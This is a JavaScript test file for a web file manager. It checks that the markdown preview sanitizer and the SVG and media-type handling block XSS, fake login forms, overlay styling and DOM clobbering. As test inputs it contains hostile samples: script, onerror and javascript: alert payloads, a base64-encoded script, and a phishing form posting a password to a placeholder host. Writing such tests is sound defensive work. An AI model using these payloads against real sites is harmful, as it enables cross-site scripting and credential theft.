// @vitest-environment jsdom
import { describe, it, expect, beforeAll, beforeEach, vi } from 'vitest';
import { readSource } from './helpers/source.js';

// Load marked + DOMPurify as the page would. Both come from jsDelivr in
// prod; in tests we import the npm packages to get deterministic versions.
let marked;
let DOMPurify;

beforeAll(async () => {
    const markedModule = await import('marked');
    marked = markedModule.marked ?? markedModule.default;
    const purifyModule = await import('dompurify');
    const createPurify = purifyModule.default ?? purifyModule;
    // dompurify needs a DOM; vitest's default jsdom-like env doesn't
    // include one unless configured. Use the isomorphic factory.
    const { JSDOM } = await import('jsdom');
    const window = new JSDOM('').window;
    DOMPurify = createPurify(window);
});

function renderSafe(content) {
    return DOMPurify.sanitize(marked.parse(content));
}

describe('_renderViewContent markdown path (sanitizer behavior)', () => {
    it('strips <script> tags', () => {
        const html = renderSafe('<script>alert(1)</script>hello');
        expect(html).not.toMatch(/<script/i);
    });

    it('strips inline event handlers', () => {
        const html = renderSafe('<img src=x onerror="alert(1)">');
        expect(html).not.toMatch(/onerror/i);
    });

    it('strips svg onload handlers', () => {
        const html = renderSafe('<svg onload="alert(1)"></svg>');
        expect(html).not.toMatch(/onload/i);
    });

    it('strips javascript: hrefs', () => {
        const html = renderSafe('[x](javascript:alert(1))');
        expect(html).not.toMatch(/javascript:/i);
    });

    it('strips iframe srcdoc', () => {
        const html = renderSafe('<iframe srcdoc="<script>alert(1)</script>"></iframe>');
        expect(html).not.toMatch(/<iframe/i);
    });

    it('preserves benign markdown formatting', () => {
        const html = renderSafe('# Title\n\n**bold** and *italic*');
        expect(html).toMatch(/<h1/);
        expect(html).toMatch(/<strong/);
        expect(html).toMatch(/<em/);
    });
});

// Harness mirrors files_media_preview.test.js: app methods from files.js on a
// stub class, with file bytes served through the chunked channel.
const filesSource = readSource('js/files.js');

function loadApp() {
    globalThis.window = globalThis;
    globalThis.window.open = vi.fn();
    globalThis.URL.createObjectURL = vi.fn(() => 'blob:preview');
    globalThis.URL.revokeObjectURL = vi.fn();
    const src = `
        class Harness {
            constructor() {
                this.currentSessionId = 'sid-1';
                this._activeFilesSessionId = 'sid-1';
                this.fileManagerPath = '/tmp';
                this.downloaded = [];
                this.sent = [];
            }
            escHtml(s) { return String(s).replace(/[&<>"']/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c])); }
            escAttr(s) { return this.escHtml(s); }
            _renderBreadcrumb() {}
            _applyFileViewMode() {}
            showConfirm() { return Promise.resolve(false); }
            showMessage() {}
            fileDownload(path) { this.downloaded.push(path); }
            ${filesSource}
        }
        const app = new Harness();
        // files.js defines its own fileDownload (chunked download); instance
        // override keeps the stub observable.
        app.fileDownload = function(path) { this.downloaded.push(path); };
        app._fileSend = function(msg, cb) {
            this.sent.push(msg);
            cb({ data: '', env: 'binary' });
        };
        app._fetchFileBytes = async function(path) {
            this.sent.push({ type: 'fetch_chunks', cwd: path });
            return { bytes: new Uint8Array([0x3c]), name: this._fileBaseName(path), totalSize: 1 };
        };
        return app;
    `;
    return new Function(src)();
}

describe('SVG media preview Open button (R2 same-origin XSS)', () => {
    beforeEach(() => {
        document.body.innerHTML = `
            <div id="fileBreadcrumb"></div>
            <div id="fileToolbar"></div>
            <div id="fileList"></div>
            <div id="fileEditor"></div>
            <button id="fileEditorToggleView"></button>
            <button id="fileEditorSaveBtn"></button>
            <span id="fileEditorEncoding"></span>
            <span id="fileEditorStatus"></span>
            <textarea id="fileEditorContent"></textarea>
            <div id="fileViewContent"></div>
        `;
    });

    it('routes the Open button to a download for image/svg+xml instead of window.open', async () => {
        const app = loadApp();
        app.fileOpen('/tmp/malicious.svg');
        await new Promise(r => setTimeout(r, 0));

        const img = document.querySelector('#fileViewContent img.file-media-preview');
        expect(img).toBeTruthy();
        const openBtn = document.querySelector('[data-file-media-action="open"]');
        expect(openBtn).toBeTruthy();

        openBtn.click();
        expect(app.downloaded).toEqual(['/tmp/malicious.svg']);
        expect(globalThis.window.open).not.toHaveBeenCalled();
    });

    it('still opens non-SVG images in a new tab', async () => {
        const app = loadApp();
        app.fileOpen('/tmp/photo.jpg');
        await new Promise(r => setTimeout(r, 0));

        const openBtn = document.querySelector('[data-file-media-action="open"]');
        openBtn.click();
        expect(app.downloaded).toEqual([]);
        expect(globalThis.window.open).toHaveBeenCalledWith('blob:preview', '_blank', 'noopener');
    });
});

// issue #16 W4-01: the file_probe answer comes from the device, and a
// compromised device can claim any type. It used to be handed to the browser
// verbatim as the Blob type, so a parameter (';charset=utf-8'), another case
// or a trailing space walked past the exact-string SVG guard above.
describe('probed media types are normalized and allow-listed (W4-01)', () => {
    beforeEach(() => {
        // #filesView wrapper: the text path only delivers a read into a live
        // Files surface (same setup as files_media_preview).
        document.body.innerHTML = `
            <div id="filesView">
                <div id="fileBreadcrumb"></div>
                <div id="fileToolbar"></div>
                <div id="fileList"></div>
                <div id="fileEditor"></div>
                <button id="fileEditorToggleView"></button>
                <button id="fileEditorSaveBtn"></button>
                <span id="fileEditorEncoding"></span>
                <span id="fileEditorStatus"></span>
                <textarea id="fileEditorContent"></textarea>
                <div id="fileViewContent"></div>
            </div>
        `;
    });

    function probeApp(probedMime) {
        const app = loadApp();
        app._fileSend = function(msg, cb) {
            this.sent.push(msg);
            cb({ data: probedMime });
        };
        return app;
    }

    const blobTypes = () => globalThis.URL.createObjectURL.mock.calls.map(call => call[0].type);

    it.each([
        'image/svg+xml;charset=utf-8',
        'IMAGE/SVG+XML; x=1',
        'image/svg+xml ',
    ])('keeps a file probed as %j inline and never opens it top-level', async (probedMime) => {
        const app = probeApp(probedMime);
        app.fileOpen('/tmp/readme.unknown');
        await new Promise(r => setTimeout(r, 0));

        expect(app.sent.map(m => m.type)).toEqual(['file_probe', 'fetch_chunks']);
        expect(document.querySelector('#fileViewContent img.file-media-preview')).toBeTruthy();

        // The guard itself: Open must never hand this blob to window.open.
        document.querySelector('[data-file-media-action="open"]').click();
        expect(globalThis.window.open).not.toHaveBeenCalled();
        expect(app.downloaded).toEqual(['/tmp/readme.unknown']);
        expect(blobTypes()).toEqual(['image/svg+xml']);
    });

    it.each(['image/avif', 'video/x-msvideo', 'application/xhtml+xml'])(
        'treats a file probed as %j (not a previewable type) as an unknown binary', async (probedMime) => {
            const app = probeApp(probedMime);
            app.showConfirm = vi.fn(async () => false);

            app.fileOpen('/tmp/blob.unknown');
            await Promise.resolve();

            expect(app.sent.map(m => m.type)).toEqual(['file_probe', 'file_list']);
            expect(app.showConfirm).not.toHaveBeenCalled();
            expect(document.querySelector('.file-download-card button')).toBeTruthy();
            expect(document.querySelector('#fileViewContent img, #fileViewContent iframe')).toBeNull();
            expect(globalThis.URL.createObjectURL).not.toHaveBeenCalled();
        });

    it('decides the viewer on the normalized type: a pdf with a parameter still previews', async () => {
        const app = probeApp('application/pdf; charset=binary');
        app.fileOpen('/tmp/manual.unknown');
        await new Promise(r => setTimeout(r, 0));

        expect(document.querySelector('#fileViewContent iframe.file-pdf-preview')).toBeTruthy();
        expect(blobTypes()).toEqual(['application/pdf']);
    });

    it('opens a file probed as text/html in the text editor, not as a document', () => {
        const app = loadApp();
        app._fileSend = function(msg, cb) {
            this.sent.push(msg);
            if (msg.type === 'file_probe') { cb({ data: 'text/html' }); return; }
            cb({ data: 'PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==', env: 'UTF-8' });
        };
        app.sessions = [];
        app.terminals = { 'sid-1': { files: null } };
        app._activateFilesInstance('sid-1');
        app.fileOpen('/tmp/page.unknown');

        expect(app.sent.map(m => m.type)).toEqual(['file_probe', 'file_read']);
        expect(globalThis.URL.createObjectURL).not.toHaveBeenCalled();
        expect(document.querySelector('#fileViewContent script, #fileViewContent img, #fileViewContent iframe')).toBeNull();
        expect(document.getElementById('fileEditorContent').value).toContain('<script>alert(1)</script>');
    });

    it('enforces the allow-list where the Blob is built, whatever the caller passes', () => {
        const app = loadApp();

        // Not previewable and no known extension: never becomes a document.
        app.fileManagerEditing = '/tmp/readme.unknown';
        app._renderMediaContent(new Uint8Array([1]), 'readme.unknown', 'text/html');
        expect(blobTypes()).toEqual(['']);
        expect(document.querySelector('#fileViewContent img, #fileViewContent video, #fileViewContent audio')).toBeNull();
        expect(app.downloaded).toEqual(['/tmp/readme.unknown']);

        // A known extension decides when the claimed type is not allowed.
        app.fileManagerEditing = '/tmp/photo.png';
        app._renderMediaContent(new Uint8Array([1]), 'photo.png', 'text/html');
        expect(blobTypes().at(-1)).toBe('image/png');
        expect(document.querySelector('#fileViewContent img.file-media-preview')).toBeTruthy();
    });
});

// issue #16 W4-02: the markdown preview ran DOMPurify with its default
// profile, which keeps forms and styling — enough to draw a fake dialog over
// the app and ship typed text off-site.
describe('markdown preview sanitizer profile (W4-02)', () => {
    beforeAll(() => {
        // files.js looks the libraries up as page globals.
        globalThis.marked = marked;
        globalThis.DOMPurify = DOMPurify;
    });

    beforeEach(() => {
        document.body.innerHTML = '<div id="filesView"><div id="fileViewContent"></div></div>';
    });

    function renderMarkdown(markdown) {
        loadApp()._renderViewContent(markdown, 'README.md');
        return document.getElementById('fileViewContent');
    }

    const elementsWith = (root, attrs) =>
        [...root.querySelectorAll('*')].filter(el => attrs.some(a => el.hasAttribute(a)));

    it('drops form controls: nothing to type into, nothing to submit', () => {
        const view = renderMarkdown([
            '## Session expired',
            '',
            '<form action="https://example.invalid/collect" method="post">',
            '<input type="password" name="password" placeholder="Password">',
            '<select name="m"><option value="1">one</option></select>',
            '<textarea name="notes"></textarea>',
            '<button type="submit">Sign in</button>',
            '</form>',
        ].join('\n'));

        expect(view.querySelectorAll('form, input, button, select, option, textarea, label, fieldset')).toHaveLength(0);
        expect(elementsWith(view, ['action', 'formaction', 'method'])).toEqual([]);
        // The words survive as plain text only.
        expect(view.textContent).toContain('Sign in');
    });

    it('drops inline styles and <style> blocks: nothing can cover the app', () => {
        const view = renderMarkdown([
            '<div style="position:fixed;inset:0;background:#fff">Unlock your keychain</div>',
            '',
            '<style>body { display: none } .modal-overlay { display: block }</style>',
        ].join('\n'));

        expect(view.querySelector('style')).toBeNull();
        expect(elementsWith(view, ['style'])).toEqual([]);
        expect(view.textContent).toContain('Unlock your keychain');
        expect(view.textContent).not.toContain('display: none');
    });

    it('drops id, name and class: no DOM clobbering, no borrowing the app own CSS', () => {
        const view = renderMarkdown(
            '<div class="modal-overlay" id="fileEditorStatus" name="omtBody">'
            + '<div class="modal">Unlock keychain</div></div>'
        );

        expect(elementsWith(view, ['id', 'name', 'class'])).toEqual([]);
        expect(view.textContent).toContain('Unlock keychain');
    });

    it('drops <dialog>, which the browser would draw above everything without any CSS', () => {
        const view = renderMarkdown('<dialog open>Session expired — sign in again</dialog>');

        expect(view.querySelector('dialog')).toBeNull();
        expect(view.textContent).toContain('sign in again');
    });

    it('keeps ordinary markdown: headings, emphasis, tables, code, safe links', () => {
        const view = renderMarkdown([
            '# Title',
            '',
            '**bold** and *italic*',
            '',
            '| a | b |',
            '|---|---|',
            '| 1 | 2 |',
            '',
            '```js',
            'let x = 1;',
            '```',
            '',
            '[docs](https://example.com/)',
        ].join('\n'));

        expect(view.querySelector('h1')?.textContent).toBe('Title');
        expect(view.querySelector('strong')?.textContent).toBe('bold');
        expect(view.querySelectorAll('table th')).toHaveLength(2);
        expect(view.querySelector('pre code')?.textContent).toContain('let x = 1;');
        const link = view.querySelector('a');
        expect(link?.getAttribute('href')).toBe('https://example.com/');
        expect(link?.getAttribute('target')).toBe('_blank');
        expect(link?.getAttribute('rel')).toBe('noopener noreferrer');
    });

    // codex r1: marked draws a task item as a disabled checkbox <input>,
    // which the profile removes — done and not-done items then looked the
    // same. The box is turned into text before sanitising.
    it('keeps the done / not-done state of task list items visible, without a form control', () => {
        const view = renderMarkdown(['- [ ] todo item', '- [x] done item', '- [X] done too'].join('\n'));
        const items = [...view.querySelectorAll('li')];

        expect(view.querySelectorAll('input')).toHaveLength(0);
        expect(items.map((li) => li.textContent.trim())).toEqual(['☐ todo item', '☑ done item', '☑ done too']);
        expect(items[0].querySelector('[role="checkbox"]')?.getAttribute('aria-checked')).toBe('false');
        expect(items[1].querySelector('[role="checkbox"]')?.getAttribute('aria-checked')).toBe('true');
        // An <input type="checkbox"> written by hand in the file becomes the
        // same inert text — there is nothing left for the profile to strip.
        const raw = renderMarkdown('<input type="checkbox" checked onclick="alert(1)"> ticked');
        expect(raw.querySelectorAll('input')).toHaveLength(0);
        expect(elementsWith(raw, ['onclick'])).toEqual([]);
        expect(raw.textContent).toContain('☑ ticked');

        // codex r2: the box is found as an element, never matched as text —
        // an unrelated attribute does not make it done, a `>` inside a quoted
        // attribute does not end the tag, and text that merely looks like an
        // <input> is left alone.
        const tricky = renderMarkdown([
            '<input type="checkbox" data-checked="no"> not done',
            '<input type="text" data-type="checkbox"> text',
            '<input type="checkbox" title="2 > 1" checked> done',
            '<span title="<input type=checkbox>">help</span>',
            'plain <input type=checkbox> inline',
        ].join('\n'));
        expect(tricky.textContent).toContain('☐ not done');
        expect(tricky.textContent).not.toContain('☐ text');
        expect(tricky.textContent).toContain('☑ done');
        expect(tricky.textContent).toContain('help');
        expect(tricky.textContent).not.toContain('☐">help');
        expect(tricky.textContent).toContain('☐ inline');
        expect(tricky.querySelectorAll('input')).toHaveLength(0);
        expect(tricky.querySelector('span[title]')?.textContent).toBe('help');
    });

    // codex r3: marked's output is parsed once, by DOMPurify. A second
    // parse (detached <template>, serialised, parsed again) lost content: a
    // stray <col> took the rest of the preview with it, and a raw <pre> lost
    // one leading newline more than the parser takes.
    it('parses the preview once: stray table markup and a raw <pre> keep their content', () => {
        expect(renderMarkdown('<col>\n\nSome text').textContent).toContain('Some text');
        expect(renderMarkdown('<pre>\n\n\nline</pre>').querySelector('pre')?.textContent).toBe('\nline');
    });

    // The mark is inserted just before the checkbox and DOMPurify removes the
    // <input> itself, so its walk of the content goes on past it.
    it('still sanitises everything after a replaced checkbox', () => {
        const view = renderMarkdown([
            '- [ ] todo',
            '',
            '<script>alert(1)</script><img src=x onerror="alert(2)">',
            '',
            '<input type="checkbox" checked> ticked <a href="javascript:alert(3)">x</a>',
        ].join('\n'));

        expect(view.querySelector('script, [onerror], a[href^="javascript"]')).toBeNull();
        expect(view.textContent).toContain('☐ todo');
        expect(view.textContent).toContain('☑ ticked');
    });

    it('removes the hook afterwards: a later sanitise keeps no trace of it', () => {
        renderMarkdown('- [x] done');

        const later = DOMPurify.sanitize('<input type="checkbox" checked>');
        expect(later).toContain('<input');
        expect(later).not.toContain('☑');
    });

    // codex r4: in browsers a form with a control named "matches" has that
    // control as its `matches` property, so calling it threw and the whole
    // preview failed to open. jsdom does not shadow the method, so the hook
    // is also handed such a node directly.
    it('survives a form with a control named "matches"', () => {
        let hook = null;
        const addHook = DOMPurify.addHook;
        DOMPurify.addHook = (name, fn) => { hook = fn; return addHook.call(DOMPurify, name, fn); };
        let view;
        try {
            view = renderMarkdown([
                '<form><input type="text" name="matches"></form>',
                '',
                'before the task list',
                '',
                '- [x] done',
            ].join('\n'));
        } finally {
            DOMPurify.addHook = addHook;
        }

        expect(view.querySelector('form, input')).toBeNull();
        expect(view.textContent).toContain('before the task list');
        expect(view.textContent).toContain('☑ done');

        const clobbered = { nodeType: 1, matches: {} };   // the form, as a browser exposes it
        expect(() => hook(clobbered)).not.toThrow();
        expect(hook(clobbered)).toBeUndefined();

        // codex r5: in WebKit a form named "createElement" is the parsed
        // document's `createElement`, so the hook must not call it on the
        // sanitised node's document. The hook is handed such a document (a
        // real one, with the method shadowed the way a named form shadows it).
        const doc = document.implementation.createHTMLDocument('');
        Object.defineProperty(doc, 'createElement', { value: 'the form named createElement', configurable: true });
        const marks = [];
        const checkbox = {
            matches: (selector) => selector.includes('checkbox'),
            hasAttribute: () => true,
            ownerDocument: doc,
            before: (mark) => marks.push(mark),
        };
        expect(() => hook(checkbox)).not.toThrow();
        expect(marks).toHaveLength(1);
        expect(marks[0]).toBeInstanceOf(HTMLSpanElement);
        expect(marks[0].ownerDocument).toBe(doc);
        expect(marks[0].textContent).toBe('☑');
    });

    // codex r1 (non-blocking follow-up): the app dispatches clicks on
    // `closest('[data-act]')` at document level, so a `data-act` attribute in
    // the file could address the app's own actions from inside the preview.
    it('drops data-* attributes: file content cannot address the app own actions', () => {
        const view = renderMarkdown([
            '<a href="https://example.invalid/" data-act="open-debug-console" data-device-id="x">link</a>',
            '<span data-act="delete-everything">span</span>',
            '<img src="data:image/png;base64,AAAA" data-x="1" alt="pic">',
        ].join('\n'));

        expect(elementsWith(view, ['data-act', 'data-device-id', 'data-x'])).toEqual([]);
        expect(view.querySelector('a')?.getAttribute('href')).toBe('https://example.invalid/');
    });
});
